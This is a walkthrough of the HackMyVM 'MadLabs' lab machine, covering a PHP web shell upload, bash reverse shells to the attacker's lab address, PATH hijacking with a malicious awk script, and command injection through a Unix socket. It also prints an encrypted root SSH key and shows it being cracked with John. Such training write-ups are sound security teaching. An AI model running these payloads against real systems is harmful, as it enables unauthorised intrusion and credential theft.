---
title: "Madlabs | HackMyVM Writeup"
date: 2026-12-12T22:25:30+05:30
description: "HackMyVM MadLabs writeup covering insecure file upload, PATH hijacking, Unix socket command injection, and SSH private key passphrase cracking."
summary: "Bypassed frontend file upload validation to obtain a www-data shell, exploited PATH hijacking to access igor, abused command injection in a Unix socket service to become frankenstein, and cracked the passphrase protecting the root SSH private key."
platform: "hackmyvm"
difficulty: "medium"
os: "Linux"
status: "active"
featured: true
featured_image: "/images/writeups/hackmyvm/MadLabs.jpg"
tags: ["linux", "web-enumeration", "gobuster", "file-upload", "upload-bypass", "phtml", "php", "rce", "path-hijacking", "scheduled-task", "unix-socket", "command-injection", "socat", "ssh", "ssh-private-key", "john-the-ripper", "password-cracking", "root", "privilege-escalation"]
skills: ["nmap", "gobuster", "web-enumeration", "burp-suite", "http-request-manipulation", "file-upload", "phtml", "php", "rce", "netcat", "penelope", "reverse-shell", "linux-enumeration", "path-hijacking", "bash-scripting", "unix-sockets", "python", "os-command-injection", "socat", "ssh", "ssh2john", "john-the-ripper", "rockyou", "password-cracking", "privilege-escalation"]
comments: false
draft: false
---

## Overview

<img width="842" height="438" alt="MadLabs" src="/images/writeups/hackmyvm/MadLabs.jpg" />

MadLabs is a medium HackMyVM machine that focuses on insecure file upload validation, Remote Code Execution, PATH hijacking, Unix domain socket command injection, and SSH private key passphrase cracking.

The attack chain moves from frontend file upload validation bypass → `.phtml` web shell → `www-data` reverse shell → PATH hijacking to obtain `igor` → command injection in the `reanimate_service.py` Unix socket service → `frankenstein` shell → root SSH private key discovery → passphrase cracking with John the Ripper → `root` SSH access.

### Key Vulnerabilities

- Insecure file upload validation
- Frontend-only file extension restrictions
- Burp Suite request manipulation to bypass upload validation
- `.phtml` web shell upload leading to Remote Code Execution
- PATH hijacking through an executable script
- Scheduled execution of a script using commands without absolute paths
- OS Command Injection in the `reanimate_service.py` Unix socket service
- Unsafe use of `os.popen()` with user-controlled input
- Root SSH private key exposed in `frankenstein`'s home directory
- Weak passphrase protecting the root SSH private key
- SSH private key passphrase cracking using John the Ripper
- Direct SSH login as root using the recovered private key


## 🔎 Enumeration

### Port Scanning

First, scan the target to identify open ports and running services using Nmap.

```bash
nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.222
```

**Results:**

```text
$ nmap -n -Pn -sVC -p- --min-rate 5000 192.168.29.222
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-12 04:16 -0800
Nmap scan report for 192.168.29.222
Host is up (0.90s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.66 ((Ubuntu))
|_http-title: Mad Labs | Medical Dashboard
|_http-server-header: Apache/2.4.66 (Ubuntu)
MAC Address: 08:00:27:71:B2:92 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 22.21 seconds

```

We can see that two ports are open:

- **22/tcp – SSH:** Remote login service.
- **80/tcp – HTTP:** Apache web server.

Since HTTP is running, let's explore the website.

## 🌐 Web Enumeration

### Exploring the Website

Open the target IP address in the browser:

```text
http://192.168.29.222
```

<img width="1918" height="854" alt="Screenshot_2026-12-12_04_26_59" src="https://github.com/user-attachments/assets/43930786-bc16-4532-a444-6e13ec9b6b41" />

The website displays a medical dashboard titled **Mad Labs | Medical Dashboard**.

At the bottom of the page, we can find a file upload option that accepts `.raw` files.

<img width="1918" height="938" alt="Screenshot_2026-12-12_04_27_39" src="https://github.com/user-attachments/assets/e38eb8c5-50ee-4395-8202-41af29737fdb" />

This upload functionality looks interesting and may provide an opportunity to investigate file upload validation.

### Directory Enumeration

Before testing the upload functionality, let's enumerate the website directories using Gobuster.

```bash
gobuster dir -u http://192.168.29.222 \
-w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt \
-b 403,404
```

**Results:**

```text
$ gobuster dir -u http://192.168.29.222 -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt -b 403,404
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://192.168.29.222
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt
[+] Negative Status codes:   403,404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
assets               (Status: 301) [Size: 357] [--> http://192.168.29.222/assets/]
css                  (Status: 301) [Size: 354] [--> http://192.168.29.222/css/]
index.html           (Status: 200) [Size: 5608]
js                   (Status: 301) [Size: 353] [--> http://192.168.29.222/js/]
uploads              (Status: 301) [Size: 358] [--> http://192.168.29.222/uploads/]
Progress: 4751 / 4751 (100.00%)
===============================================================
Finished
===============================================================
```

The `/uploads/` directory is particularly interesting because it may contain files submitted through the upload functionality.

### Exploiting the File Upload Functionality

Let's create a simple PHP web shell and save it with a `.raw` extension.

**webshell.raw**

```php
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd']);
    }
?>
</pre>
</body>
<script>document.getElementById("cmd").focus();</script>
</html>
```

Upload the file through the website.

<img width="1918" height="512" alt="Screenshot_2026-12-12_04_45_53" src="https://github.com/user-attachments/assets/a3d7feeb-d3d1-4a3e-9db4-82860cd713d5" />

<img width="1918" height="403" alt="Screenshot_2026-12-12_04_49_21" src="https://github.com/user-attachments/assets/e0c29f77-9230-49e6-a104-ff61078ad8c8" />

<img width="1918" height="277" alt="Screenshot_2026-12-12_04_49_44" src="https://github.com/user-attachments/assets/c92e196d-4052-4620-af66-0834628b6c65" />


The file uploads successfully, but it does not execute as PHP.

Now, let's try uploading a file with the `.php` extension.

<img width="1918" height="938" alt="Screenshot_2026-12-12_04_39_43" src="https://github.com/user-attachments/assets/1390a5bb-934a-46bb-948e-b861f45ae4e9" />

The application displays the following error:

```text
[FRONTEND ERROR] Security Error:
Only validated .raw biometric structures are accepted by the frontend perimeter.
```

One interesting detail is the phrase `FRONTEND ERROR`. This suggests that the restriction may be enforced by frontend validation.

However, we need to inspect the actual HTTP request to understand whether the backend also validates the file extension.

### Bypassing Frontend Validation with Burp Suite

Let's open Burp Suite, intercept the file upload request, and inspect its parameters.

Modify the uploaded filename extension to `.raw` -> `.phtml` in the intercepted request so that the server receives the PHTML file rather than the `.raw` filename.

Forward the modified request.

<img width="1559" height="668" alt="Screenshot_2026-12-12_04_52_25" src="https://github.com/user-attachments/assets/b28c428f-9597-49b5-97a8-261ba4a9adf2" />

The PHP web shell is successfully uploaded.

Now, navigate to the uploaded file inside the `/uploads/` directory and test command execution.

<img width="1918" height="938" alt="image" src="https://github.com/user-attachments/assets/74e0a6b5-95ba-4ae4-b57c-6d0dc9a5fdf3" />

We can execute system commands through the web shell, confirming Remote Code Execution as the `www-data` user.

### Obtaining a Reverse Shell

Let's establish a reverse shell to interact with the target more comfortably.

Start a listener using Penelope:

```bash
penelope -p 4444
```

Execute the following payload through the web shell:

```bash
bash -c 'bash -i > /dev/tcp/192.168.29.56/4444 0>&1'
```

We receive a reverse shell, Verify the current user:

```text
$ penelope -p 4444

[+] Listening for reverse shells on 0.0.0.0:4444 -> 127.0.0.1 • 192.168.29.56
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => madlabs 192.168.29.222 Linux-x86_64 👤 www-data(33) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/arc/.penelope/sessions/madlabs~192.168.29.222-Linux-x86_64/2026_12_12-05_10_44-072-www-data(33).log
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
www-data@madlabs:/var/www/html/uploads$ id ; whoami 
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
www-data@madlabs:/var/www/html/uploads$
```

We now have initial access to the machine as `www-data`.

## 🐚 Initial Access – www-data

### Enumerating Local Users

Let's identify the users available on the target system.

```bash
cat /etc/passwd | grep bash
```

**Output:**

```text
root:x:0:0:root:/root:/bin/bash
frankenstein:x:1000:1000:Frankenstein:/home/frankenstein:/bin/bash
igor:x:1001:1001::/home/igor:/bin/bash
```

We can identify two regular users:

- `frankenstein`
- `igor`

Next, let's investigate accessible files and directories.

### Discovering the Laboratory Directory

During enumeration, we discover an interesting directory `/opt/laboratory`, Let's inspect its contents.

```bash
cd /opt/laboratory
ls -la
```

**Output:**

```text
total 20
drwxrwxr-x 3 igor         madmanagers 4096 Oct 24 22:12 .
drwxr-xr-x 3 root         root        4096 Oct 24 20:13 ..
drwxrwx--- 2 frankenstein madmanagers 4096 Oct 24 20:41 monsters
-rw-rw---- 1 frankenstein madmanagers 1068 Oct 24 22:05 reanimate_service.py
-rwxr-xr-x 1 igor         madmanagers 1356 Oct 24 22:12 reanimator_core
```

The `reanimator_core` executable is particularly interesting because we have permission to read and execute it.

Let's inspect its contents.

### Identifying PATH Hijacking

```bash
cat reanimator_core
```

**Source code:**

```bash
#!/bin/bash
# ----------------------------------------------------------------------
# MASTER'S WILL BE DONE! 
# This wretched creation of mine monitors the unholy voltage currents 
# from the heavens and forces them onto our public web-display.
#
# It breathes... it pulses... IT RUNS AUTOMATICALLY! 
# Every single minute, the cronjob awakens this script from its slumber, 
# just as the Master commanded. Do not touch the dials, or Igor will 
# suffer the consequences!
# ----------------------------------------------------------------------

JSON_OUTPUT="/var/www/html/js/voltage_metrics.json"

TIME_SEED=$(date +%s)

BASE_CALC=$(( (TIME_SEED * 73 + 101) % 2000 ))
if [ $BASE_CALC -lt 0 ]; then
    BASE_CALC=$(( -BASE_CALC ))
fi

VOLTAGE_INT=$(( 8000 + BASE_CALC ))

RAW_VOLTAGE=$(echo "$VOLTAGE_INT" | awk '{print substr($1,1,3)"."substr($1,4,1)}')
CLEAN_VOLTAGE=$(echo "$RAW_VOLTAGE" | cut -d'.' -f1)

if [ "$CLEAN_VOLTAGE" -gt 900 ]; then
    STATUS="STORM COVERAGE: OPTIMAL"
    COIL_STATUS="FLATLINE OVERRIDE ACTIVE"
else
    STATUS="STORM COVERAGE: FLUCTUATING"
    COIL_STATUS="CORE REANIMATION STABILIZING"
fi

echo "{" > "$JSON_OUTPUT"
echo "  \"voltage\": \"${RAW_VOLTAGE} GV\"," >> "$JSON_OUTPUT"
echo "  \"coverage\": \"$STATUS\"," >> "$JSON_OUTPUT"
echo "  \"core_status\": \"$COIL_STATUS\"" >> "$JSON_OUTPUT"
echo "}" >> "$JSON_OUTPUT"
```

The script uses the commands `awk` and `cut` without specifying their absolute paths.

For example:

```bash
awk '{print substr($1,1,3)"."substr($1,4,1)}'
```

Instead of using:

```bash
/usr/bin/awk
```

This creates a potential **PATH Hijacking** vulnerability.

If the script runs with a privileged user's permissions and its PATH searches a directory writable by us before the legitimate system binary directory, we may be able to execute our own program instead.

The script comments indicate that it is executed automatically every minute. We can investigate this behavior by creating a malicious executable named `awk`.

## Escalating from www-data to igor

Move to the writable uploads directory `/var/www/html/uploads`

Create a malicious file named `awk` containing a reverse shell payload.

```bash
echo -e '#!/bin/bash\nbash -c "bash -i > /dev/tcp/192.168.29.56/443 0>&1"' > awk
```

Make the file executable:

```bash
chmod +x awk
```

Now start a listener on our attacking machine:

```bash
penelope -p 443
```

When the scheduled script executes and resolves `awk` to our malicious executable, it triggers the reverse shell. We receive a connection as `igor`.

```text
$ penelope -p 443 
[+] Listening for reverse shells on 0.0.0.0:443 -> 127.0.0.1 • 192.168.29.56
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => madlabs 192.168.29.222 Linux-x86_64 👤 igor(1001) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/arc/.penelope/sessions/madlabs~192.168.29.222-Linux-x86_64/2026_12_12-06_02_01-925-igor(1001).log
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
igor@madlabs:~$ id ; whoami ;hostname
uid=1001(igor) gid=1001(igor) groups=1001(igor),1002(madmanagers)
igor
madlabs
igor@madlabs:~$ 
```

Great! We have successfully escalated from `www-data` to `igor`.

## 🔐 Privilege Escalation – igor to frankenstein

### Inspecting the Reanimation Service

During our earlier enumeration, we discovered another interesting file `/opt/laboratory/reanimate_service.py`.

Since `igor` belongs to the `madmanagers` group, we can read this file.

```bash
cat /opt/laboratory/reanimate_service.py
```

**Source code:**

```python
#!/usr/bin/env python3
import socket
import os

SOCKET_DIR = "/run/madlabs"
SOCKET_PATH = "/run/madlabs/reanimate.sock"

if not os.path.exists(SOCKET_DIR):
    os.makedirs(SOCKET_DIR, mode=0o770, exist_ok=True)

if os.path.exists(SOCKET_PATH):
    os.remove(SOCKET_PATH)

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind(SOCKET_PATH)
server.listen(5)

while True:
    try:
        conn, _ = server.accept()
        data = conn.recv(1024).decode('utf-8').strip()
        if not data:
            conn.close()
            continue

        if data.startswith("STATUS:"):
            _, monster_id = data.split(":", 1)
            cmd = f"cat /opt/laboratory/monsters/{monster_id}.status 2>/dev/null"
            stream = os.popen(cmd)
            output = stream.read()

            if not output:
                output = "SUBJECT NOT FOUND IN THE MATRIX\n"

            conn.sendall(output.encode('utf-8'))
        else:
            conn.sendall(b"UNKNOWN LAB PROTOCOL. ACCESS DENIED.\n")

        conn.close()
    except Exception:
        pass
```

#### Understanding the Service

The Python script performs the following operations:

1. Creates a Unix domain socket at `/run/madlabs/reanimate.sock`.
2. Waits for incoming local connections.
3. Accepts requests beginning with `STATUS:`.
4. Extracts the supplied `monster_id`.
5. Uses the supplied value to construct a shell command.
6. Returns the command output to the connected client.

The important part is:

```python
_, monster_id = data.split(":", 1)

cmd = f"cat /opt/laboratory/monsters/{monster_id}.status 2>/dev/null"

stream = os.popen(cmd)
```

The application directly inserts user-controlled input into a shell command.

Because `os.popen()` executes the constructed command through a shell, specially crafted input can introduce additional commands.

This creates an `OS Command Injection` vulnerability.

### Exploiting Command Injection

Let's verify the vulnerability by sending a crafted request to the Unix socket.

```bash
echo "STATUS:2004; whoami ;" | socat - UNIX-CONNECT:/run/madlabs/reanimate.sock
```

**Output:**

```text
igor@madlabs:~$ echo "STATUS:2004; whoami ;" | socat - UNIX-CONNECT:/run/madlabs/reanimate.sock
frankenstein
igor@madlabs:~$
```

The command executes successfully and returns `frankenstein`.

This confirms that we can execute commands through the vulnerable service.

### Obtaining a Reverse Shell as frankenstein

Now let's use the same vulnerability to obtain a reverse shell.

Start a listener on our attacking machine:

```bash
penelope -p 9999
```

Send the reverse shell payload through the Unix socket:

```bash
echo "STATUS:2004; bash -c 'bash -i > /dev/tcp/192.168.29.56/9999 0>&1' ;" | socat - UNIX-CONNECT:/run/madlabs/reanimate.sock
```

We receive a reverse shell as `frankenstein`.

```text
$ penelope -p 9999
[+] Listening for reverse shells on 0.0.0.0:9999 -> 127.0.0.1 • 192.168.29.56
➤  🏠 Main Menu (m) 💀 Payloads (p) 🔄 Clear (Ctrl-L) 🚫 Quit (q/Ctrl-C)
[+] [New Reverse Shell] => madlabs 192.168.29.222 Linux-x86_64 👤 frankenstein(1000) 😍️ Session ID <1>
[+] ⭐ Agent deployed via /usr/bin/python3
[+] Interacting with session [1] • PTY • Menu key F12 ⇐
[+] Session log: /home/arc/.penelope/sessions/madlabs~192.168.29.222-Linux-x86_64/2026_12_12-06_27_27-318-frankenstein(1000).log
─────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
frankenstein@madlabs:/opt/laboratory$ id ;whoami ;hostname
uid=1000(frankenstein) gid=1001(igor) groups=1001(igor),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),1002(madmanagers)
frankenstein
madlabs
frankenstein@madlabs:/opt/laboratory$ 
```

We have successfully escalated from `igor` to `frankenstein`.

## 👑 Privilege Escalation – frankenstein to root

### Discovering the Root SSH Private Key

Let's enumerate the home directory of `frankenstein`.

During the investigation, we discover an interesting file inside the `.ssh` directory:

```text
id_rsa_root
```

This appears to be an encrypted SSH private key belonging to the root user.

Let's inspect the file:

```bash
cat ~/.ssh/id_rsa_root
```
```
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0AAAAGAAAABCwwWRCHw
qCpuoTiVbcOBM6AAAAGAAAAAEAAAEXAAAAB3NzaC1yc2EAAAADAQABAAABAQDg2HCVr/fi
9sc53NXE4+2VkdLMA5k3gehiz8TuGHqFImnClMj7FtAtfkxATBf7N+PcpukzJ+uwHh3qWE
MqE/2y8G1+lKkDtpZOSc6JuF3P+ocMDy9a/UiCB8wdZw7SmhZQgNRzRolwiT6b2OSCbOC8
s7l0MOxvr6gzVfz7ZqzX93VxS5t3lrebsFeOZ9auO3h5u3l5G9M7c8dTIUqSWb1QoHCM1E
lCx1y8WHaopu87YxZM9xSLUilS69lBqoEwln1PGfxnfqeqmyAaSbs2RR9DCCQsd0zGscxW
cHIhLOSYlGKIBJoF812ccQy2nmv6IXqwy1HSR7mUazwSoail5HZLAAAD0J1h1+LjCS7ZAO
ip7VBKyet9CMWn0UwnqOfv05oD/oBjukDvpMDfZUrKvf7DEZRuyCMqjajIjFHVsEVhfVDM
xp270iaH88y433WkzZojr/Cu9OzLxJPx2jWOgEEKiXdFgUJhOiByH0O1AggEd/KVevM01R
GBY3MBVqjPZmBoPwGFdOAVNdjA09D8ZVFQ3Y+Dwh7QVVO3sI7bV6rMd8E2RkDRRNOzEqZp
5JVsS2uOHpnXQ5JoGkNOElyUWv99eQIsZxhyDHEF4AEvYdMNW9fCPGLQFpSE5UkEfsjBaB
rUSAyRUxq6uj/vSJzc66TfOvKichYg6rGW4Ce/hel29BfHX/0SulPGZpr4NOBN8OGG+UEX
WLkNuxmZhtQLwoo4RPougZi/LGEv4gyDlhratk2vEjdbu1NVanQqYnqGkbZY0GAYETV2Ri
/Mgc1Rhfjj8e6DwaVIRKdLLpw6RBCaDFbigw5lYeqHYVgKjZ1BnOOBURYPrxHXBE0z+1cO
L4+rDr8833NH/oFGoKqo3ubGD+2TnpG2Jx3qEk0H5hQSrp++7XsfziMGSrFAMfpsUg8FV6
iMmQyEOS/r516DRMkPSM9YJQ4J4Db42+l6ij8QJU1kRop3EoC8+H0jvfeXZ/Zwa0cBPAH4
0XVuPJ3NY6FkhMYk7DKCPX2oSKKLsEttj/YQ7e3ccMaYpcAClsEt+4KtMfGOrheYWanBwH
PpafU2Z/tAvDkTIqWqChUdZaGzlQkJNr3ydQQYy+8l0UIrb10PD06vsPKbiRtcoDKWpVRE
TpVGBQ5q51ASAleAAB1PQRPxwz3czYF9QEsQnAUjNZ9cj2yJzj6n+Pz0iOuV+miMyVXysf
gnaqVSr0MX5qP6G0CELzHUPGx8+enAlNrbZ1N+Oj5KUbEM38Kh7Px0mF08MgSc8qNgl+b8
J9O2jRe2z3AA4ynAPoM9UeT5sFfT38lurRxwSw85J3y7+Od2FPekHzCt3dDkaGAZNGc0IY
kF91TBJHRUeA9zXkIu3p6wePSTHKtQ1BfrZLYqFybE5+ttRwJiS5elBtvxkXCTQyLgNnfb
1ijy/riC+t6+rpKachTraIynCVG7GASRQxMCKaSUkDqhNO2M3KuGThjnpNWQGOMZRXtrz9
PP1bDIShngmyTrv1CER/daCkMtNqw7GSUOFjPzrjyTICMgr0HVjxLUdv1PNjKkAXHM9LNt
BtG7fhsIF6uo5GVUjyH3K7ZVuL5ItzDYwUmrezkDVkrRwRw7zTE26/A1rU2v2iySxosOSN
qvUhPyYNqzbCBurcSjFG+wxPVCRew=
-----END OPENSSH PRIVATE KEY-----
```

The key is protected by a passphrase, so we need to crack it before using it.

### Cracking the SSH Key Passphrase

First, transfer the private key to our attacking machine.

Convert the SSH private key into a format that John the Ripper can process:

```bash
ssh2john id_rsa_root > hash.txt
```

Now use the RockYou wordlist to crack the passphrase:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

**Result:**

```text
$ john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 2 for all loaded hashes
Cost 2 (iteration count) is 24 for all loaded hashes
Will run 6 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
hal******        (id_rsa_root)     
1g 0:00:01:39 DONE (2026-12-12 06:39) 0.01001g/s 25.96p/s 25.96c/s 25.96C/s twister..keith
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

John successfully cracks the passphrase.

### Logging in as root

Before using the private key, set the correct permissions:

```bash
chmod 600 id_rsa_root
```

Now connect to the target using the root private key:

```bash
ssh -i id_rsa_root root@192.168.29.222
```

Enter the recovered passphrase when prompted.

```text
$ ssh -i id_rsa_root root@192.168.29.222
Enter passphrase for key 'id_rsa_root': 
Welcome to Ubuntu 26.04.1 LTS (GNU/Linux 7.0.0-38-generic x86_64)

 * Documentation:  https://docs.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/pro

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.
Last login: Fri Oct 30 10:03:43 2026 from 10.0.2.3
root@madlabs:~# id ; whoami ; hostname
uid=0(root) gid=0(root) groups=0(root)
root
madlabs
root@madlabs:~# 
```
We successfully log in as root.

<badge color="success">Root access obtained</badge>

We have successfully compromised the machine and obtained root access.

## 🏁 Flags

### User Flag

The user flag is located at:

```bash
cat /home/frankenstein/user.txt
```

```text
HMV{tr1ck_0r_tr34t_g1v3_m3_r00t_**_*_****_****_****_******}
```

### Root Flag

The root flag is located at:

```bash
cat /root/root.txt
```

```text
HMV{n0t_4_gh0st_j1st_4_r00t_****_**_****_******}
```

---

## 🚀 Key Takeaways

- **File Upload Bypass:** Frontend validation can sometimes be bypassed by inspecting and modifying the actual HTTP request.
- **PATH Hijacking:** Executing binaries without absolute paths can be dangerous when an attacker controls a directory searched earlier in the PATH.
- **Command Injection:** Never insert untrusted input directly into shell commands. Use safe APIs and validate input.
- **SSH Key Security:** Private keys should be protected with strong passphrases and restrictive file permissions.
- **Privilege Escalation:** Proper enumeration of scripts, services, permissions, and credentials can reveal multiple paths to higher privileges.


Learn → Break → Defend → Repeat.

